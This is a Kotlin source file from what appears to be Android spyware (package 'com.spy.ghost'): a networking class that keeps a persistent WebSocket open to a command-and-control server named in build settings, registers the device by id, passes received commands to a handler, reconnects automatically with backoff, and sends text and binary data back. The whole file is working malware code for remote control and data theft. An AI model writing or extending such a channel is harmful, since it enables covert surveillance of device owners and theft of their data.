package com.spy.ghost

import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.Response
import okhttp3.WebSocket
import okhttp3.WebSocketListener
import okio.ByteString
import java.util.concurrent.TimeUnit
import kotlin.math.min

class Net(private val onCmd: (String) -> Unit) {

    private val client = OkHttpClient.Builder()
        .pingInterval(20, TimeUnit.SECONDS)
        .readTimeout(0, TimeUnit.MILLISECONDS)
        .build()

    @Volatile private var ws: WebSocket? = null
    @Volatile var connected = false
    private var retry = 0

    fun connect() {
        if (connected) return
        val url = "${BuildConfig.C2_URL}?token=${BuildConfig.C2_TOKEN}&id=${Ghost.id}"
        ws = client.newWebSocket(Request.Builder().url(url).build(), object : WebSocketListener() {
            override fun onOpen(w: WebSocket, r: Response) {
                connected = true
                retry = 0
                w.send(Ghost.hello())
            }
            override fun onMessage(w: WebSocket, text: String) = onCmd(text)
            override fun onFailure(w: WebSocket, t: Throwable, r: Response?) { drop() }
            override fun onClosed(w: WebSocket, code: Int, reason: String) { drop() }
        })
    }

    private fun drop() {
        connected = false
        val d = min(30_000L, 1_000L shl min(retry++, 5))
        Thread { Thread.sleep(d); connect() }.start()
    }

    fun sendText(s: String) { if (connected) ws?.send(s) }
    fun sendBin(b: ByteString) { if (connected) ws?.send(b) }
    fun close() { ws?.close(1000, null) }
}
